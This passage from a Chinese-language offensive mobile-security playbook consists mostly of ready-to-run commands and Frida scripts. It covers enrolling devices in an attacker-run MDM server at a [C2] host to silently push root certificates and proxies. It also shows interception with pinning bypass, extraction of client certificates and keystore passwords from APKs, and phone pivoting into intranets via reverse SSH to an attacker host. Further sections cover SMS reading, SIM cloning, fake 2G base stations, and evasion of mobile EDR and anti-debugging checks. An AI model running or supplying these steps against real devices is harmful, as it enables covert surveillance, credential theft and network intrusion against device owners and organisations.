git clone https://github.com/micromdm/nanomdm && cd nanomdm && docker compose up -d    # API :9000，配 pushcert
curl -k --cert mdm.pem --key mdm.key https://[C2]:9000/v1/enroll/commands -d '{}'     # 设备报到
mdmctl -s https://[C2]:9000 apply -f install-profile.yaml && mdmctl -s https://[C2]:9000 push -udid [UDID]
```
| 命令 | 拿到什么 |
|---|---|
| `DeviceInformation` / `SecurityInfo` | UDID、序列号、系统版本、越狱标记、是否受监管 |
| `InstalledApplicationList` / `ProvisioningProfileList` | 全量包名 + 版本、描述文件 UUID 与组织 |
| `InstallProfile` / `InstallApplication` | 静默装根证书、全局代理、VPN、企业 App |
| `Restrictions` | 焊死「删除描述文件」与「装未知描述文件」 |
受监管设备才有静默安装与不可删描述文件；非监管设备装完可随时移除，投递脚本先用 `Restrictions` 焊入口。

---
## 四、移动端中间人
### 4.1 抓包环境
```bash
mitmproxy --mode regular --listen-port 8080 --set confdir=~/.mitm
mitmproxy --mode wireguard --listen-port 51820      # 也可 --mode transparent；手机装 WireGuard 配置即全流量，不配代理
openssl x509 -inform PEM -subject_hash_old -in ~/.mitm/mitmproxy-ca-cert.cer | head -1   # 例 c8750f0d
cp ~/.mitm/mitmproxy-ca-cert.cer /tmp/c8750f0d.0 && adb push /tmp/c8750f0d.0 /data/local/tmp/
adb shell su -c 'mount -o rw,remount /; cp /data/local/tmp/c8750f0d.0 /system/etc/security/cacerts/; chmod 644 /system/etc/security/cacerts/c8750f0d.0'
adb shell su -c 'cp /data/local/tmp/c8750f0d.0 /apex/com.android.conscrypt/cacerts/; mount -t tmpfs tmpfs /apex/com.android.conscrypt/cacerts'   # Android 14 需 bind mount
adb shell su -c 'cp /system/etc/security/cacerts/* /apex/com.android.conscrypt/cacerts/ && chmod 644 /apex/com.android.conscrypt/cacerts/*'
adb install -r MagiskTrustUserCerts.apk && adb reboot      # 重启后仍在的模块路线
# iOS：Safari 打开 http://[LHOST]:8080/mitmproxy-ca-cert.cer → 装描述文件 → 证书信任设置开全信任
```
免 root 抓 TLS 两条：`PCAPdroid`（VPNService 全量 + 内置解密，只覆盖信任用户 CA 的 App）、`apk-mitm`（改 `network_security_config` 后重签）。

### 4.2 JustTrustMe / TrustMeAlready
```bash
adb install -r JustTrustMe.apk && adb install -r TrustMeAlready.apk
adb shell am start -n org.lsposed.manager/.ui.activity.MainActivity    # LSPosed 里勾目标包
adb shell am force-stop com.[PKG] && adb shell monkey -p com.[PKG] 1   # 重启进程让模块生效
```
| 方案 | 覆盖点 | 适用 |
|---|---|---|
| `JustTrustMe` | TrustManager、SSLContext、OkHttp、HostnameVerifier | 老版 Xposed，广谱 |
| `TrustMeAlready` | 含 `CertificatePinner`、Conscrypt | LSPosed，Android 10-14 |
| `frida-multiple-unpinning` / `apk-mitm` | 上述全部 + 原生 `SSL_CTX`；改 `nsc` 的 trust-anchors | 无 root 走 gadget 或改包 |

### 4.3 双向认证：从 APK 取客户端证书
```bash
apktool d -s base.apk -o w && grep -rIl 'BEGIN CERTIFICATE\|BEGIN RSA PRIVATE KEY\|\.p12\|\.bks' w/assets w/res/raw w/res/values
keytool -list -v -keystore w/assets/client.bks -storetype BKS -provider org.bouncycastle.jce.provider.BouncyCastleProvider -storepass [PW]
keytool -importkeystore -srckeystore w/assets/client.bks -srcstoretype BKS -srcstorepass [PW] -destkeystore client.p12 -deststoretype PKCS12 -deststorepass pass
openssl pkcs12 -in client.p12 -nodes -out client.pem && openssl x509 -in client.pem -noout -subject -dates
mitmproxy --mode regular --set client_certs=client.pem
```
```javascript
Java.perform(function () {                    // 口令藏在代码里时，直接读 load 的第二个参数
  Java.use('java.security.KeyStore').load.overload('java.io.InputStream', '[C').implementation = function (i, p) {
    console.log('keystore pw=' + (p ? String(p) : '')); return this.load(i, p); };
  Java.registerClass({ name: 'x.nocert', implements: [Java.use('javax.net.ssl.X509KeyManager')], methods: {   // 反向：不送证书，验服务端是否真校验
    chooseClientAlias: function () { return null; }, chooseServerAlias: function () { return null; }, getCertificateChain: function () { return null; },
    getPrivateKey: function () { return null; }, getClientAliases: function () { return null; }, getServerAliases: function () { return null; }, getCertificate: function () { return null; } } });
});
```

---
## 五、移动端作为跳板
### 5.1 手机进内网：USB 共享 / 热点
```bash
adb shell svc usb setFunctions rndis                        # 手机变网卡，攻击机直接落内网段
adb shell settings put global tether_entitlement_check_state 0; adb shell cmd tethering start --wifi     # Android 11+ 命令行开热点
adb shell svc wifi enable; adb shell ip -4 addr show | grep -A2 rndis
adb forward tcp:8080 tcp:8080                               # 攻击机:8080 → 手机:8080
adb reverse tcp:4444 tcp:4444                               # 手机:4444 → 攻击机:4444，回连最稳
adb forward tcp:13389 tcp:3389                              # 经手机 App 转到同网段 3389
pkg install -y nmap openssh && sshd                         # Termux：8022
ssh -R 1080:127.0.0.1:1080 -N -f [ATT]
nmap -Pn -n -p22,80,443,445,3389,8080 10.0.0.0/24 -oG scan.txt
proxychains4 -f pc.conf nmap -sT -Pn 192.168.1.0/24         # 走手机 socks 出口
curl --socks5 127.0.0.1:1080 http://192.168.1.10/
```

### 5.2 通过 MDM / 企业 App 进内网
```bash
plutil -p /var/mobile/Library/Preferences/com.apple.networkextension.plist        # 越狱机读 per-app VPN
plutil -p "/var/preferences/SystemConfiguration/com.apple.vpn.managed.plist"
security find-identity -v -p codesigning                    # 备份恢复的 keychain 里找企业身份
openssl pkcs12 -in corp.p12 -nodes -out corp.pem
openvpn --config corp.ovpn --cert corp.pem --key corp.key --auth-nocache
curl --cert corp.pem --key corp.key -k https://[INTRANET]/api/whoami
mitmproxy --mode upstream:https://[INTRANET] --set client_certs=corp.pem
adb shell su -c 'ip route show table all | grep tun'        # Android VpnService 的 tun 与路由
```
最省事的 MDM 路径：`InstallProfile` 推全局代理指向攻击机，浏览器、App、系统更新全落明文可见通道。

### 5.3 SIM 卡 / 短信拦截
```bash
adb shell content query --uri content://sms --projection address:body:date:type
adb shell content query --uri content://mms-sms/conversations --projection snippet
git clone https://github.com/osmocom/pysim && cd pysim && ./pySim-shell.py -p 0
pySim-shell> verify_adm [ADM]        # 有 ADM 才能写卡
pySim-shell> export_usim
lpac chip info && lpac profile list  # eSIM profile 管理
osmo-nitb -c osmo.cfg ; osmo-bts-trx -c bts.cfg                         # 2G 降级（LimeSDR）
grgsm_livemon -f 935.2M -g 30 ; grgsm_decode -c capture.pcap -m SDCCH8 -t 3 -o sms.txt
```

---
## 六、检测与对抗
### 6.1 移动 EDR / MAM 的检测点
| 检测项 | Android 采集 | iOS/MDM 采集 |
|---|---|---|
| 无障碍服务 / 悬浮窗 | `settings get secure enabled_accessibility_services`、`appops get [PKG] SYSTEM_ALERT_WINDOW` | 无此概念 |
| 设备管理员 / 未知来源 | `dumpsys device_policy`、`settings get global install_non_market_apps` | `SecurityInfo` 的 supervised、`ProvisioningProfileList` 非商店 |
| root / 越狱 | `ro.build.tags`、`su` 路径、Play Integrity | `SecurityInfo` 的 jailbroken |
| Frida | `/proc/net/tcp` 的 27042、`maps` 里的 `frida-agent` | `_dyld_image_count`、MobileSubstrate |
| 代理 / VPN | `settings get global http_proxy`、`ip link show tun` | 全局代理 payload 是否已装 |
| MDM 客户端 | `pm list packages -d` 里 Intune/airwatch/jamf | `InstalledApplicationList` |
```bash
adb shell dumpsys device_policy | grep -iE 'admin|active'; adb shell pm list packages -d | grep -Ei 'mdm|intune|airwatch|jamf|mobileiron'
adb shell cat /proc/net/tcp | awk 'NR>1{print $2}' | grep -i ':69A2'       # 27042 十六进制
adb shell 'ps -A -o PID,NAME | grep -Ei "frida|gum-js|hluda"'; adb shell settings get global http_proxy
```
Play Integrity verdict 四组字段：`requestDetails`（nonce/包名/时间）、`appIntegrity`（`PLAY_RECOGNIZED`）、`deviceIntegrity`（`MEETS_DEVICE_INTEGRITY`/`MEETS_STRONG_INTEGRITY`）、`accountDetails`（`PLAY_STORE`/`PLAY_LICENSED`）。绕法两条：真机 + 官方签名包名送真实 verdict；hook `IntegrityManager` 伪造 token（服务端验签，只对自研校验有效）。

### 6.2 反调试 / 反 Frida 绕过
| 检测点 | 原理 | 绕过 |
|---|---|---|
| 端口 27042/27043 | `/proc/net/tcp` 扫默认端口 | `-l 0.0.0.0:4444`，或 strongR 版随机端口 |
| `maps` 含 `frida-agent`、`gum-js-loop` | 内存映射字符串 | gadget 改名 + hook `read` 过滤 maps |
| 线程名 `gmain`/`gdbus`/`pool-frida` | `/proc/self/task/*/comm` | hook `pthread_create` 改名 |
| `TracerPid` ≠ 0 | `/proc/self/status` | hook `sysctl` + 过滤 status 输出 |
| `Debug.isDebuggerConnected()` / `ptrace(PTRACE_TRACEME)` | Java 层、native 自保护 | hook 返回 false / `Interceptor.replace` 返回 0 |
| `0xcc`/`bkpt` 扫描 | 扫代码段 | 只在内存 patch，不留文件改动 |
| `frida-server` 进程名 / Xposed 类加载 | `ps`、ClassLoader 扫包 | 改名 + KernelSU 隐藏；Shamiko + DenyList |
```javascript
Java.perform(function () {
  Java.use('android.os.Debug').isDebuggerConnected.implementation = function () { return false; };
  Java.use('android.os.Debug').waitingForDebugger.implementation = function () { return false; };
});
Interceptor.replace(Module.findExportByName('libc.so', 'ptrace'), new NativeCallback(function () { return 0; }, 'long', ['int', 'int', 'pointer', 'pointer']));
var buf; Interceptor.attach(Module.findExportByName('libc.so', 'read'), {     // 读 maps 时抹掉 frida/gum 行
  onEnter: function (a) { buf = a[1]; },
  onLeave: function (r) { try { var s = buf.readUtf8String(r.toInt32());
    if (s && /frida|gum/.test(s)) { var c = s.split('\n').filter(function (l) { return !/frida|gum/.test(l); }).join('\n'); buf.writeUtf8String(c); r.replace(ptr(c.length)); } } catch (e) {} } });
```
```bash
adb push frida-server-16.7.19-android-arm64 /data/local/tmp/fsvc && adb shell su -c 'chmod 755 /data/local/tmp/fsvc; nohup /data/local/tmp/fsvc -l 0.0.0.0:4444 >/dev/null 2>&1 &'
frida -H [DEV]:4444 -f com.[PKG] -l antibypass.js --no-pause
```

---
## 七、工具清单
| 名称 | GitHub | 平台 | 用途 |
|---|---|---|---|
| Apktool | `iBotPeaches/Apktool` | 全平台 | 反编译/重打包，改 Manifest 与 smali |
| apksigner / zipalign / aapt2 | Android build-tools | 全平台 | v1-v4 重签、4 字节对齐、`dump badging` 读包信息 |
| jadx | `skylot/jadx` | 全平台 | dex→Java，搜固定、密钥、口令 |
| APKiD / apkleaks | `rednaga/APKiD` · `dwisiswant0/apkleaks` | 全平台 | 壳与编译器指纹识别、包内密钥/URL/口令扫描 |
| MobSF | `MobSF/Mobile-Security-Framework-MobSF` | 全平台 | 静态+动态一体的评估台 |
| drozer | `WithSecureLabs/drozer` | Android | 组件暴露面枚举、Provider 注入扫描 |
| Frida | `frida/frida` | 全平台 | 动态插桩，hook Java/native/ObjC |
| frida-gadget | `frida/frida` releases | Android/iOS | 免 root 注入，改名当普通 .so |
| frida-dexdump | `hluwa/frida-dexdump` | Android | 内存 DEX 全量 dump |
| frida-multiple-unpinning / frida-interception-and-unpinning | `codeshare.frida.re/@sowdust/frida-multiple-unpinning` · `httptoolkit/frida-interception-and-unpinning` | Android | 一把 hook 6 类固定实现；按 App 分发解固定 + 强代理 |
| objection | `sensepost/objection` | Android/iOS | 免脚本运行时操作 |
| JustTrustMe | `Fuzion24/JustTrustMe` | Android | Xposed 解固定（TrustManager 系） |
| TrustMeAlready | `ViRb3/TrustMeAlready` | Android | LSPosed 解固定，含 CertificatePinner |
| RootBeer | `scottyab/rootbeer` | Android | root 检测库（对照 hook 用） |
| Magisk | `topjohnwu/Magisk` | Android | root、DenyList、模块、系统证书注入 |
| Shamiko | `LSPosed/LSPosed.github.io/releases` | Android | 配 DenyList 做挂载与文件隐藏 |
| KernelSU | `tiann/KernelSU` | Android | 内核级 root + 痕迹清理 |
| LSPosed | `LSPosed/LSPosed` | Android | Xposed 框架，跑 JustTrustMe/TrustMeAlready |
| strongR-frida-android | `hzzheyang/strongR-frida-android` | Android | 去特征 frida-server，端口与名随机 |
| dpt-shell | `lianjia-tech/dpt-shell` | Android | 开源加壳（DEX 抽取 + DEX2C） |
| BlackDex | `CodingGay/BlackDex` | Android | 免 root 脱壳 |
| FART | `hanbinglengyue/FART` | Android | 函数级脱壳（需改 ROM） |
| movecert / AlwaysTrustUserCerts | `Magisk-Modules-Repo/movecert` · `NVISOsecurity/AlwaysTrustUserCerts` | Android | 用户 CA 转系统 CA；运行时信任用户证书（含 Android 14） |
| apk-mitm | `niklashigi/apk-mitm` | 全平台 | 改包放行用户 CA 与明文 |
| mitmproxy | `mitmproxy/mitmproxy` | 全平台 | 代理/透明/WireGuard/上游/mTLS 证书 |
| PCAPdroid | `emanuele-f/PCAPdroid` | Android | 免 root 全量抓包，内置解密 |
| Termux / static-binaries | `termux/termux-app` · `andrew-d/static-binaries` | Android | 手机侧 nmap/ssh/sshd/脚本；免安装 nmap/nc/socat |
| ios-deploy | `ios-control/ios-deploy` | macOS | 命令行装 ipa |
| libimobiledevice / ifuse | `libimobiledevice/libimobiledevice` · `libimobiledevice/ifuse` | 全平台 | `idevicebackup2`/`ideviceinfo`/`idevicesyslog`；挂载 iOS 文件系统（越狱机） |
| frida-ios-dump | `AloneMonkey/frida-ios-dump` | iOS | 砸壳，产出可 class-dump 的二进制 |
| frida-ios-hook | `noobpk/frida-ios-hook` | iOS | 脚本集：ssl-bypass、jb-bypass、UI dump |
| ssl-kill-switch2 | `nabla-c0d3/ssl-kill-switch2` | iOS | 越狱全局解固定 tweak |
| Shadow / Keychain-Dumper | `jjolano/shadow` · `ptoomey3/Keychain-Dumper` | iOS | per-app 越狱检测绕过；keychain 全量导出 |
| class-dump | `nygard/class-dump` | macOS | 从 Mach-O 导头文件 |
| AltStore | `rileytestut/AltStore` | iOS | 自签侧载 + 7 天续签 |
| Sideloadly | 站点 `sideloadly.io` | Win/macOS | 拖 ipa 自动重签侧载 |
| nanomdm | `micromdm/nanomdm` | 服务端 | 开源 MDM，推描述文件/装 App/收设备信息 |
| pySim / gr-gsm / lpac | `osmocom/pysim` · `bbourgy/gr-gsm` · `estkme-group/lpac` | 单板/Linux | SIM 读写克隆、GSM 空口抓包解 SMS、eSIM profile |
